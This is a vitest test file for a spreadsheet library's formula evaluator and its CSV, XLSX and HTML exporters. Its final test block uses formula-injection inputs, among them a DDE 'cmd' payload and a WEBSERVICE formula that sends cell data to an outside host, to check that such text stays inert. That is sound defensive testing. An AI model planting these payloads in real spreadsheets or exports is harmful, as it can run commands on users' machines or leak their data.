import { runInNewContext } from "node:vm";
import { describe, expect, it } from "vitest";

import { sheetToCsv } from "./csv.js";
import { evaluateSheet, type EvaluatedCell } from "./formula.js";
import { normalizeSheetSpec } from "./normalize.js";
import { renderSheetHtml } from "./render.js";
import { sheetClientScript } from "./render-script.js";
import { SHEET_SPEC_VERSION, type CellValue, type SheetSpec, type SheetTab } from "./types.js";
import { sheetToXlsx } from "./xlsx.js";

/** One column of numbers with a gap and a word in it, and a formula under it. */
function under(
  formula: string,
  cells: readonly CellValue[] = [10, null, "n/a", 20],
): EvaluatedCell {
  return evaluateSheet({
    name: "t",
    columns: [{ header: "x", type: "number" }],
    rows: [...cells, formula].map((cell) => [cell]),
  }).rows.at(-1)![0]!;
}

function spec(...sheets: SheetTab[]): SheetSpec {
  return { version: SHEET_SPEC_VERSION, title: "t", sheets };
}

const textTab = (...texts: string[]): SheetTab => ({
  name: "t",
  columns: [{ header: "x", type: "text" }],
  rows: texts.map((text) => [text]),
});
const workbook = (value: SheetSpec): string => Buffer.from(sheetToXlsx(value)).toString("utf8");

describe("formulas give what Excel and LibreOffice give", () => {
  it.each<[string, CellValue]>([
    ["=AVERAGE(A2:A5)", 15],
    ["=COUNT(A2:A5)", 2],
    ["=MIN(A2:A5)", 10],
    ["=MAX(A2:A5)", 20],
    ["=PRODUCT(A2:A5)", 200],
    ["=SUM(A2:A5)", 30],
    ["=COUNT(A3:A4)", 0],
    ["=SUM(A3:A4)", 0],
    ["=AVERAGE(A3:A4)", "#DIV/0!"],
    ["=A3+1", 1],
    ["=A4+1", 1], // #VALUE! in Excel; 1.9.0 counted a word as 0, and the workbook has N(A4)
    ['="n/a"+1', null],
    ['="0"+1', 1],
    ["=IFERROR(A4+1,7)", 7],
    ["=IFERROR(ROUND(A4+1,0),7)", 7],
    ["=IFERROR(A4,7)+1", 1],
    ["=IFERROR(IFERROR(1,2)+A4,7)", 7],
    ["=A1+1", 1], // the header is a word, too
    ["=ROUND(-2.5,0)", -3],
    ["=ROUND(1.005,2)", 1.01],
    ["=ROUND(1234,-2)", 1200],
    ["=2^3^2", 64],
    ["=-2^2", 4],
    ["=0.3-0.1-0.2", 0],
    ['=IF(A2>5,"high","low")', "high"],
    ["=IF(A3=0,1,2)", 1],
    ["=IFERROR(1/0,7)", 7],
    ['="Total: "&A2', "Total: 10"],
    ["=1234567890123*1", 1234567890123],
    ["=SUM( A2 : A5 )", 30],
    ['=IF("no",1,2)', "#VALUE!"],
    ['=IF("12",1,2)', null], // an error in Excel, 1 in LibreOffice
    ["=2^-2000", null], // 0 in Excel, #NUM! in LibreOffice
    ["=10^400>1", "#NUM!"],
    ["=1/10^400", "#NUM!"],
    ["=1/1E400", "#NUM!"], // also when it is written in the formula itself
    ["=1E400>1", "#NUM!"],
    ["=IFERROR(1E400,7)", 7],
    ["=1/(10^200*10^200)", "#NUM!"],
    ["=1/SUM(10^308,10^308)", "#NUM!"],
    ["=ABS(1,2)", "=ABS(1,2)"], // no spreadsheet takes two arguments here, so it is a text
    ["=VLOOKUP(1)", "=VLOOKUP(1)"],
  ])("%s", (formula, value) => {
    expect(under(formula).value).toBe(value);
  });

  it("writes a range with spaces in it the plain way", () => {
    expect(under("=SUM( A2 : A5 )").formula).toBe("SUM(A2:A5)");
    expect(workbook(spec(textTab("=SUM(t!A2 : B4)")))).toContain("<f>SUM('t'!A2:B4)</f>");
  });

  it("gives every row of a long running total its sum", () => {
    const rows = Array.from({ length: 10_000 }, (_, i): CellValue[] => [
      i + 1,
      `=SUM(A2:A${i + 2})`,
      `=AVERAGE(A2:A${i + 2})`,
    ]);
    const columns = ["a", "b", "c"].map((header) => ({ header, type: "number" as const }));
    const evaluated = evaluateSheet({ name: "t", columns, rows }).rows;
    expect([0, 1, 9_999].map((r) => evaluated[r]!.slice(1).map((cell) => cell.value))).toEqual([
      [1, 1],
      [3, 1.5],
      [50_005_000, 5000.5],
    ]);
  });

  it("leaves the rest to the spreadsheet program when a table reads too many cells", () => {
    const rows = Array.from({ length: 10_000 }, (_, i): CellValue[] => [
      1,
      1,
      i < 2_600 ? "=SUM(A2:B10001)" : null,
    ]);
    const columns = ["a", "b", "c"].map((header) => ({ header, type: "number" as const }));
    const evaluated = evaluateSheet({ name: "t", columns, rows }).rows;
    expect(evaluated[0]![2]!.value).toBe(20_000);
    expect(evaluated[2_599]![2]).toMatchObject({ value: null, uncomputed: true });
  }, 30_000);

  it("joins texts up to what a cell holds and leaves longer ones to the spreadsheet program", () => {
    // Every row doubles the text above it: after 27 rows it is longer than any string can be.
    const made = normalizeSheetSpec({
      title: "t",
      sheets: [textTab("name", ...Array.from({ length: 27 }, (_, i) => `=A${i + 2}&A${i + 2}`))],
    });
    const cells = evaluateSheet(made.sheets[0]!).rows.map((row) => row[0]!);
    expect(cells[12]!.value).toBe("name".repeat(4096));
    for (const cell of cells.slice(14))
      expect(cell).toMatchObject({ value: null, uncomputed: true });
    expect(workbook(made)).toContain('<c r="A29"><f>A28&amp;A28</f></c>');
    expect(sheetToCsv(made)).toContain("'=A28&A28");
    expect(renderSheetHtml(made)).toContain("=A28&amp;A28");
  });

  it.each([
    [
      "a formula that joins one text twenty thousand times",
      32_767,
      Array(20_000).fill("A2").join("&"),
    ],
    ["a formula that names a text longer than a cell holds", 32_768, "A2"],
  ])("gives no value to %s", (_, length, formula) => {
    expect(under(`=${formula}`, ["n".repeat(length)])).toMatchObject({
      value: null,
      uncomputed: true,
    });
  });

  it("leaves the rest to the spreadsheet program when the texts of a table are too long together", () => {
    const rows = Array.from({ length: 10_000 }, (_, i): CellValue[] => [
      i === 0 ? "n".repeat(15_000) : null,
      "=A2&A2",
    ]);
    const columns = ["a", "b"].map((header) => ({ header, type: "text" as const }));
    const cells = evaluateSheet({ name: "t", columns, rows }).rows.map((row) => row[1]!);
    expect(cells.filter((cell) => cell.uncomputed !== true)).toHaveLength(666);
    expect(cells[665]!.value).toHaveLength(30_000);
  });

  it("makes no larger page of fifty tabs full of long texts than of one", () => {
    // Eleven rows double the text, forty copy it. The page writes "&" with five characters and holds each text three times.
    const tab = (name: string): SheetTab => ({
      ...textTab(
        "&".repeat(8),
        ...Array.from({ length: 11 }, (_, i) => `=A${i + 2}&A${i + 2}`),
        ...Array.from({ length: 40 }, () => "=A13"),
      ),
      name,
    });
    const made = spec(...Array.from({ length: 50 }, (_, i) => tab(`t${i}`)));
    const page = renderSheetHtml(made);
    expect(page.length).toBeLessThan(65_000_000);
    // The tab exported alone has the values that it has in the page and in the workbook.
    const inPage = [...page.matchAll(/ data-export="(?:&amp;){16384}"/g)].length;
    expect(inPage).toBe(50 * 3);
    expect(sheetToCsv(made, { sheetIndex: 7 }).match(/^&{16384}$/gm)).toHaveLength(3);
    expect(workbook(made).match(/<v>(?:&amp;){16384}<\/v>/g)).toHaveLength(50 * 3);
  }, 30_000);

  it.each([
    ['=0.0000001&"x"', "0.0000001x"],
    ['=-1.5/10^10&"x"', "-0.00000000015x"],
    ['=A2/3&"x"', "3.33333333333333x"],
    ['=10^15&"x"', "1000000000000000x"],
    ['=10^20&"x"', null], // "1E+20x" in Excel, "1E+020x" in LibreOffice
  ])("writes the number in %s as a spreadsheet does", (formula, value) => {
    expect(under(formula).value).toBe(value);
  });

  it("goes through ten thousand rows that each read the next one", () => {
    const rows = Array.from({ length: 10_000 }, (_, i): CellValue[] => [
      i === 9_999 ? 1 : `=A${i + 3}+1`,
    ]);
    expect(
      evaluateSheet({ name: "t", columns: [{ header: "x", type: "number" }], rows }).rows[0]![0]!
        .value,
    ).toBe(10_000);
  });
});

describe("a formula over a cell that holds text", () => {
  const money = (header: string) => ({ header, type: "currency" as const, unit: "$" });
  /** Money in, money out and the balance of three months; `out` is what the second month has for money out. */
  const balance = (out: CellValue): SheetTab => ({
    name: "t",
    columns: ["In", "Out", "Balance"].map(money),
    rows: [
      [1000, 200, "=A2-B2"],
      [500, out, "=C2+A3-B3"],
      [300, 100, "=C3+A4-B4"],
    ],
  });
  const made = (tab: SheetTab): SheetTab =>
    normalizeSheetSpec({ title: "t", sheets: [tab] }).sheets[0]!;
  const column = (tab: SheetTab, c: number) => evaluateSheet(tab).rows.map((row) => row[c]!.value);

  it.each(["-", "—", "n/a", "none", "TBD", " "])("counts %j as 0 in a running balance", (word) => {
    // A sheet that 1.9.0 stored is not made again, so the tab is read as it is, too.
    for (const tab of [balance(word), made(balance(word))]) {
      expect(tab.rows).toEqual(balance(word).rows);
      expect(column(tab, 2)).toEqual([800, 1300, 1500]);
      expect(evaluateSheet(tab)).toMatchObject({ notes: [], doubts: [] });
    }
    expect(sheetToCsv(spec(balance(word)))).toBe(
      `In,Out,Balance\r\n1000,200,800\r\n500,${word === "-" ? "'-" : word},1300\r\n300,100,1500`,
    );
    // Excel gives #VALUE! for the word itself.
    const xml = workbook(spec(balance(word)));
    expect(xml).toContain("<f>C2+A3-N(B3)</f><v>1300</v>");
    expect(xml).toContain("<f>C3+A4-B4</f><v>1500</v>");
    expect(renderSheetHtml(spec(balance(word)))).toContain('title="C3  =C2+A3-B3"');
  });

  it.each([
    ["200 (est.)", "is text, so a formula that calculates with it has no value here"],
    ["03/04/2025", "is text, so a formula that calculates with it has no value here"],
    ["2.500 USD", "is text, so a formula that calculates with it has no value here"],
    [
      "£5",
      "is in another currency, so it stays text and sums leave it out. A formula that calculates with such a text has no value here.",
    ],
  ])("gives no value for %j and says so, also in the CSV file", (text, note) => {
    for (const tab of [balance(text), made(balance(text))]) {
      expect(tab.rows).toEqual(balance(text).rows); // no cell is emptied
      expect(column(tab, 2)).toEqual([800, null, null]);
      expect(evaluateSheet(tab).notes).toEqual([expect.stringContaining(`Out: "${text}" ${note}`)]);
    }
    const csv = sheetToCsv(spec(balance(text)));
    expect(csv).toContain(`,'=C2+A3-B3\r\n300,100,'=C3+A4-B4\r\n\r\n# Notes\r\n`);
    expect(csv).toContain(note);
    expect(workbook(spec(balance(text)))).toContain("<f>C2+A3-B3</f></c>");
  });

  // A formula of the first row that reads the row above it reads the header.
  it.each(["Balance", "2025", "Balance 2025", "Q1", "03/2025", "5 €", "5%"])(
    "counts the header %j as 0, as 1.9.0 did",
    (header) => {
      const rows: CellValue[][] = [
        [1000, 200, "=C1+A2-B2"],
        [500, 5, "=C2+A3-B3"],
        [300, 100, "=C3+A4-B4"],
      ];
      for (const type of ["currency", "text"] as const) {
        const tab: SheetTab = {
          name: "t",
          columns: [money("In"), money("Out"), { header, type }],
          rows,
        };
        for (const each of [tab, made(tab)]) {
          expect(each.rows).toEqual(rows);
          expect(column(each, 2)).toEqual([800, 1295, 1495]);
          expect(evaluateSheet(each)).toMatchObject({ notes: [], doubts: [] });
        }
        expect(sheetToCsv(spec(tab))).toBe(
          `In,Out,${header}\r\n1000,200,800\r\n500,5,1295\r\n300,100,1495`,
        );
        expect(workbook(spec(tab))).toContain("<f>N(C1)+A2-B2</f><v>800</v>");
      }
    },
  );

  it.each<[string, CellValue, string]>([
    // A spreadsheet program can read "2025" as a number and "Jan 2025" as a day, so N() stands inside of IFERROR, too.
    ["=IFERROR(A1+1,7)", 1, "IFERROR(N(A1)+1,7)"],
    ["=IF(A1,1,2)", 2, "IF(N(A1),1,2)"],
    ["=ROUND(-A1,0)+A1%", 0, "ROUND(-N(A1),0)+N(A1)%"],
    ["=SUM(A1:A2)", 5, "SUM(A1:A2)"],
    ["=COUNT(A:A)", 1, "COUNT(A:A)"],
    ['=A1&" plan"', "2025 plan", 'A1&" plan"'],
  ])("reads the header 2025 in %s", (formula, value, inFile) => {
    const tab: SheetTab = {
      name: "t",
      columns: [{ header: "2025", type: "text" }, money("Out")],
      rows: [[5, formula]],
    };
    expect(column(tab, 1)).toEqual([value]);
    expect(evaluateSheet(tab)).toMatchObject({ notes: [], doubts: [] });
    expect(workbook(spec(tab))).toContain(`<f>${inFile.replaceAll("&", "&amp;")}</f><v>`);
  });

  it("takes the word of a header for an error inside of IFERROR, as spreadsheet programs do", () => {
    expect(under("=IFERROR(A1+1,7)").value).toBe(7);
  });

  const textColumns = (...rows: CellValue[][]): SheetTab =>
    made({ name: "t", columns: ["Item", "Value"] as never, rows });

  it.each<[CellValue[], string, number]>([
    [["5", "6"], "=SUM(B2:B3)", 11],
    [["$1,200", "$300"], "=SUM(B2:B3)", 1500],
    [["$49", "120"], "=B2*B3", 5880],
    [["5", "6"], "=AVERAGE(B2:B3)+COUNT(B2:B3)", 7.5],
    [["5", "n/a"], "=MAX(B2:B3)-MIN(B2:B3)", 0],
  ])("counts numbers written in a text column: %j %s", (cells, formula, value) => {
    const tab = textColumns(["a", cells[0]!], ["b", cells[1]!], ["Sum", formula]);
    expect(column(tab, 1)).toEqual([...cells, value]);
    const { notes, doubts } = evaluateSheet(tab);
    expect(notes).toEqual([]);
    expect(doubts).toEqual([
      expect.stringContaining(
        `Value: "${cells[0]}" is a number written as text. The formulas here count it, but a spreadsheet program may leave it out. Give the column the type "number" to be sure.`,
      ),
    ]);
    expect(sheetToCsv(spec(tab))).not.toContain("Notes");
    expect(workbook(spec(tab))).toContain('<sheet name="Notes"');
  });

  it.each(["7 EUR", "192.168.100.200", "1.234.567", "\u22125"])(
    "does not count %j in a column that is not one for numbers, as before",
    (text) => {
      for (const type of ["text", "date"] as const) {
        const tab: SheetTab = {
          name: "t",
          columns: [{ header: "Value", type }, money("Total")],
          rows: [
            [text, "=SUM(A2:A3)"],
            ["5", "=A2+B2"],
          ],
        };
        expect(column(tab, 1)).toEqual([5, null]);
        expect(evaluateSheet(tab).notes).toEqual([
          expect.stringContaining(`Value: "${text}" is text, so a formula that calculates with it`),
        ]);
      }
    },
  );

  it.each<[string, SheetTab["columns"][number]["type"], string, string]>([
    ["a text", "currency", `${"n".repeat(59)}😀 5 and more`, "is text, so a formula"],
    ["an amount of other money", "currency", `£5${" ".repeat(45_000)}`, "is in another currency"],
    ["a number in a text column", "text", `5${" ".repeat(45_000)}`, "is a number written as text"],
    ["a number with two readings", "number", `1.234${" ".repeat(45_000)}`, "is read as 1.234"],
  ])("cuts the text of a cell in its note: %s", (_, type, text, why) => {
    const { notes, doubts } = evaluateSheet({
      name: "t",
      columns: [
        { header: "Out", type, ...(type === "currency" ? { unit: "$" } : {}) },
        money("Total"),
      ],
      rows: [[text, "=A2+1+SUM(A2:A2)"]],
    });
    const start = [...text].slice(0, 60).join("");
    expect([...notes, ...doubts]).toEqual([expect.stringContaining(`Out: "${start}…" ${why}`)]);
  });

  it("says nothing about a text column that no formula calculates with", () => {
    const tab = textColumns(
      ["a", "5"],
      ["€6", "1.234"],
      ["$7", '=A2&" "&B2'],
      ["b", "=COUNT(A5:A5)"],
    );
    expect(evaluateSheet(tab)).toMatchObject({ notes: [], doubts: [] });
    expect(column(tab, 1)).toEqual(["5", "1.234", "a 5", 0]);
  });

  it("does not add two currencies in a text column", () => {
    const tab = textColumns(["a", "$5"], ["b", "€6"], ["Sum", "=SUM(B2:B3)"]);
    expect(column(tab, 1)).toEqual(["$5", "€6", 0]);
    expect(evaluateSheet(tab).notes).toEqual([
      expect.stringContaining('Value: "$5" is one of several currencies in this column'),
    ]);
  });

  it("counts TRUE as 1 in a sum, as 1.9.0 did, and says that another program may not", () => {
    const tab: SheetTab = {
      name: "t",
      columns: ["Task", "Done", "Result"].map((header) => ({ header, type: "text" })),
      rows: [
        ["a", true, "=SUM(B2:B4)/3"],
        ["b", true, "=AVERAGE(B2:B4)"],
        ["c", false, "=COUNT(B2:B4)"],
        [null, "=SUM(B2:B4)", "=MAX(B2:B4)-MIN(B2:B4)+PRODUCT(B2,B3)"],
        [null, "=SUM(B2,B3)", "=SUM(A2:B4)"],
        [null, "=B2+B3", "=B2"],
      ],
    };
    for (const each of [tab, made(tab)]) {
      expect(each.rows).toEqual(tab.rows);
      expect(column(each, 1)).toEqual([true, true, false, 2, 2, 2]);
      expect(column(each, 2)).toEqual([2 / 3, 2 / 3, 3, 2, 2, true]);
      expect(evaluateSheet(each)).toMatchObject({
        notes: [],
        doubts: [
          "Done: The sums here count TRUE as 1 and FALSE as 0, but a spreadsheet program may leave them out. Enter 1 and 0 to be sure.",
        ],
      });
    }
    expect(sheetToCsv(spec(tab))).toBe(
      "Task,Done,Result\r\na,TRUE,0.666666666667\r\nb,TRUE,0.666666666667\r\nc,FALSE,3\r\n,2,2\r\n,2,2\r\n,2,TRUE",
    );
    const xml = workbook(spec(tab));
    expect(xml).toContain('<c r="B2" t="b"><v>1</v></c>'); // the cell itself stays TRUE
    expect(xml).toContain("<f>SUM(B2:B4)</f><v>2</v>");
    expect(xml).toContain("Done: The sums here count TRUE as 1");
    expect(renderSheetHtml(spec(tab))).toContain("Done: The sums here count TRUE as 1");
  });

  it("says nothing about TRUE and FALSE that every program counts, or none", () => {
    const tab: SheetTab = {
      name: "t",
      columns: [{ header: "Done", type: "text" }, money("In"), { header: "Paid", type: "number" }],
      rows: [
        [true, "=IF(A2,5,0)", true],
        [false, "=A2+A3", true],
        [null, "=SUM(B2:B3)", "=SUM(C2:C3)"],
      ],
    };
    expect(column(tab, 1)).toEqual([5, 1, 6]);
    expect(column(tab, 2)).toEqual([1, 1, 2]);
    expect(evaluateSheet(tab)).toMatchObject({ notes: [], doubts: [] });
  });

  it("keeps the number that a formula takes from a text column", () => {
    const tab: SheetTab = {
      name: "t",
      columns: [{ header: "Item", type: "text" }, money("Price"), money("Total")],
      rows: [
        ["$1,200", "=A2", "=B2*2"],
        ["-", "=A3", "=B3+1"],
        [null, "=SUM(B2:B3)", '=IF(A3="-",A2&"!",0)'],
      ],
    };
    expect(column(tab, 1)).toEqual([1200, "-", 1200]);
    expect(column(tab, 2)).toEqual([2400, 1, "$1,200!"]);
  });

  it("does not take a word in a column of dates for the day 0", () => {
    const tab: SheetTab = {
      name: "t",
      columns: [
        { header: "Start", type: "date" },
        { header: "End", type: "date" },
        { header: "Days", type: "number" },
        { header: "Days or 0", type: "number" },
      ],
      rows: [
        ["2025-04-03", "2025-04-10", "=B2-A2", "=IFERROR(B2-A2,0)"],
        ["2025-04-03", "TBD", "=B3-A3", "=IFERROR(B3-A3,0)"],
      ],
    };
    expect(column(tab, 2)).toEqual([7, null]);
    expect(column(tab, 3)).toEqual([7, 0]);
    expect(evaluateSheet(tab).notes).toEqual([expect.stringContaining('End: "TBD" is text')]);
  });

  it("follows the condition of an IF over a word, and has no note for the way it does not take", () => {
    const tab: SheetTab = {
      name: "t",
      columns: [money("Out"), money("Paid")],
      rows: [
        ["-", "=IF(A2,A2,0)+1"],
        ["5 (est.)", '=IF(A3="5 (est.)",7,A3*2)'],
        ["12", "=IF(A4,1,2)"],
      ],
    };
    expect(column(tab, 1)).toEqual([1, 7, 1]);
    expect(evaluateSheet(tab).notes).toEqual([]);
    expect(workbook(spec(tab))).toContain("<f>IF(N(A2),A2,0)+1</f><v>1</v>");
  });

  it.each(["5 (est.)", "12"])(
    "leaves the condition %j to the spreadsheet program, with a note",
    (text) => {
      const tab: SheetTab = {
        name: "t",
        columns: [{ header: "Text", type: "text" }, money("Paid")],
        rows: [[text, "=IF(A2,1,2)"]],
      };
      expect(column(tab, 1)).toEqual([null]);
      expect(evaluateSheet(tab).notes).toEqual([
        expect.stringContaining(`Text: "${text}" is text`),
      ]);
    },
  );

  it("writes N() inside of IFERROR, too", () => {
    const tab: SheetTab = {
      name: "t",
      columns: [money("Out")],
      rows: [["-"], ["=IFERROR(A2,7)+1"]],
    };
    expect(workbook(spec(tab))).toContain("<f>IFERROR(N(A2),7)+1</f><v>1</v>");
  });

  it("computes nothing over a circle", () => {
    const rows = [
      [1, "=B3+A2"],
      [2, "=B2+A3"],
      [3, "=B3+A4"],
      [4, "=SUM(B2:B4)"],
      [5, "=A6*2"],
    ];
    const tab = made({ name: "t", columns: [money("In"), money("Balance")], rows });
    expect(column(tab, 1)).toEqual([null, null, null, null, 10]);
    expect(tab.rows.map((row) => row[1])).toEqual([null, null, null, null, "=A6*2"]);
  });

  it("reads a very long word many times in no time", () => {
    const rows = Array.from({ length: 10_000 }, (_, i): CellValue[] => [
      i === 0 ? "n".repeat(32_000) : null,
      "=A2+1",
    ]);
    const start = performance.now();
    expect(column({ name: "t", columns: [money("In"), money("Out")], rows }, 1).at(-1)).toBe(1);
    expect(performance.now() - start).toBeLessThan(2_000);
  });
});

describe("a formula that only a spreadsheet program computes", () => {
  it.each([
    ['=SUMIF(A2:A5,">5")', 'SUMIF(A2:A5,"&gt;5")'],
    ["=MEDIAN(A2:A5)", "MEDIAN(A2:A5)"],
    ["=SUM(A2:A5)+COUNTIF(A2:A5,10)", "SUM(A2:A5)+COUNTIF(A2:A5,10)"],
    ['=TEXTJOIN(",",TRUE,A2:A5)', '_xlfn.TEXTJOIN(",",TRUE,A2:A5)'],
  ])("%s is in the file without a saved value", (formula, inFile) => {
    const tab: SheetTab = {
      name: "t",
      columns: [{ header: "x", type: "number" }],
      rows: [[10], [null], ["n/a"], [20], [formula], ["=A6*2"]],
    };
    const [cell, reader] = evaluateSheet(tab)
      .rows.slice(4)
      .map((row) => row[0]!);
    expect(cell).toMatchObject({ value: null, uncomputed: true });
    expect(cell!.error).toBeUndefined();
    expect(reader).toMatchObject({ value: null, uncomputed: true }); // what reads it has no value either
    const xml = workbook(spec(tab));
    expect(xml).toMatch(
      new RegExp(
        `<c r="A6"[^>]*><f>${inFile.replace(/[()+*?.]/g, "\\$&").replace(/"/g, '(?:&quot;|")')}</f></c>`,
      ),
    );
    expect(xml).toContain('fullCalcOnLoad="1"');
  });

  it("names another tab as it is called in the file", () => {
    const long = "Quarterly revenue by region and product";
    const summary: SheetTab = {
      name: "Summary",
      columns: [{ header: "x", type: "number" }],
      rows: [[`='${long}'!A2`], ["=Missing!A2"]],
    };
    const data: SheetTab = { name: long, columns: [{ header: "x", type: "number" }], rows: [[42]] };
    const xml = workbook(spec(summary, data)).replace(/&apos;|&#39;/g, "'");
    expect(xml).toContain(`<f>'${long.slice(0, 31)}'!A2</f></c>`);
    // Excel wants to repair a file with a formula over a tab that it does not have.
    expect(xml).toContain(">='Missing'!A2</t>");
  });

  it.each([
    ["it is longer than Excel takes", `1${"+1".repeat(4_100)}`],
    ["it holds a longer text than Excel takes", `COUNT(1,2)&"${"n".repeat(256)}"`],
    ["it has more brackets than Excel takes", `${"(".repeat(65)}1${")".repeat(65)}`],
    ["it holds a larger number than Excel takes", "1/1E400"],
    ["it reads itself", "A2"],
  ])("is not in the file when %s", (_, formula) => {
    const tab: SheetTab = {
      name: "t",
      columns: [{ header: "x", type: "number" }],
      rows: [[`=${formula}`]],
    };
    const { value } = evaluateSheet(tab).rows[0]![0]!;
    const xml = workbook(spec(tab));
    expect(xml).not.toContain("<f>");
    expect(xml).toContain(typeof value === "number" ? `<v>${value}</v>` : `>${value}</t>`);
  });

  it("empties a long chain of errors and keeps the formulas that are valid over the empty cells", () => {
    // Every row divides by the empty cell that the row above it became.
    const rows = [[0, null], ...Array.from({ length: 9_000 }, (_, i) => [`=1/A${i + 2}`, null])];
    rows.push(["=SUM(A2:A9002)+7", "=A2:A9002"], ["=IFERROR(A9002,3)", "=B9003"]);
    const made = normalizeSheetSpec({
      title: "t",
      sheets: [
        { name: "t", columns: ["a", "b"].map((header) => ({ header, type: "number" })), rows },
      ],
    }).sheets[0]!;
    expect(made.rows.filter((row) => row[0] !== null)).toEqual([
      [0, null],
      ["=SUM(A2:A9002)+7", "=SUM(A2:A9002)"],
      ["=IFERROR(A9002,3)", "=B9003"],
    ]);
    const last = evaluateSheet(made)
      .rows.slice(-2)
      .map((row) => row.map((cell) => cell.value));
    expect(last).toEqual([
      [7, 0],
      [0, 0],
    ]);
  });

  it("is an empty cell in a made sheet when it only names columns that are not there", () => {
    const made = normalizeSheetSpec({
      title: "t",
      sheets: [textTab("=C2", "=SUM(C2:D9)", "kept")],
    });
    expect(made.sheets[0]!.rows).toEqual([[null], [null], ["kept"]]);
  });

  it("stays in a made sheet instead of becoming 0", () => {
    const made = normalizeSheetSpec({
      title: "t",
      sheets: [
        {
          name: "t",
          columns: [{ header: "x", type: "number" }],
          rows: [[1], ["=MEDIAN(A2:A2)"], ["=B2/0"], ["=1/0"]],
        },
      ],
    });
    expect(made.sheets[0]!.rows).toEqual([[1], ["=MEDIAN(A2:A2)"], [null], [null]]);
  });
});

describe("text of a person never becomes a formula", () => {
  const texts = [
    "=== Total ===",
    "=Revenue*2",
    '=WEBSERVICE("https://example.com/?q="&A1)',
    '=HYPERLINK("https://example.com")',
    "=cmd|' /C calc'!A0",
    "+49 30 1234",
    "-5 degrees",
    "@team",
  ];

  it("is a text cell in the workbook", () => {
    const xml = workbook(spec(textTab(...texts)));
    expect(xml).not.toContain("<f>");
    expect(xml.match(/<c r="A[2-9]" t="inlineStr" s="\d+">/g)).toHaveLength(texts.length);
    expect(xml).toContain('<t xml:space="preserve">=== Total ===</t>');
  });

  it("gets an apostrophe in the CSV file and in the CSV button of the page", () => {
    const value = spec(textTab("=Revenue*2", "＝1+1", "@team"));
    const fromExport = sheetToCsv(value);
    expect(fromExport.split("\r\n")).toEqual(["x", "'=Revenue*2", "'＝1+1", "'@team"]);
    const button = sheetClientScript()
      .split("\n")
      .find((line) => line.includes("function csvCell("))!;
    const csvCell = runInNewContext(`${button};csvCell`) as (
      text: string,
      numeric?: boolean,
    ) => string;
    expect(["=Revenue*2", "＝1+1", "@team"].map((text) => csvCell(text))).toEqual([
      "'=Revenue*2",
      "'＝1+1",
      "'@team",
    ]);
    expect(csvCell("-5", true)).toBe("-5");
  });

  it("keeps a text that reads as a formula when it has a leading apostrophe", () => {
    const value = spec(textTab("'=1+1"));
    expect(evaluateSheet(value.sheets[0]!).rows[0]![0]).toMatchObject({
      value: "=1+1",
      numeric: false,
    });
    expect(workbook(value)).toContain(">=1+1</t>");
    expect(renderSheetHtml(value)).toContain(">=1+1</td>");
  });

  it.each([" =SUM(B2:B3)", "\n=SUM(B2:B3)", "\t \u00a0=SUM($B$2:$B$3) "])(
    "is still a formula in a made sheet with a space or a line break before it: %j",
    (formula) => {
      const made = normalizeSheetSpec({
        title: "t",
        sheets: [
          {
            name: "t",
            columns: ["Item", { header: "Amount", type: "currency", unit: "$" }],
            rows: [
              ["a", 1200],
              ["b", 300],
              ["Total", formula],
              ["Tax", "=B4*10%"],
              [" === x ===", " =x"],
            ],
          },
        ],
      });
      expect(made.sheets[0]!.rows.slice(2)).toEqual([
        ["Total", "=SUM(B2:B3)"],
        ["Tax", "=B4*10%"],
        [" === x ===", " =x"],
      ]);
      expect(sheetToCsv(made)).toBe(
        "Item,Amount\r\na,1200\r\nb,300\r\nTotal,1500\r\nTax,150\r\n' === x ===,' =x",
      );
      expect(workbook(made)).toContain("<f>SUM(B2:B3)</f><v>1500</v>");
    },
  );

  it("does not give up on a whole formula because it cannot be one", () => {
    const made = normalizeSheetSpec({
      title: "t",
      sheets: [textTab("=== Total ===", "=Revenue*2")],
    });
    expect(made.sheets[0]!.rows).toEqual([["=== Total ==="], ["=Revenue*2"]]);
  });
});
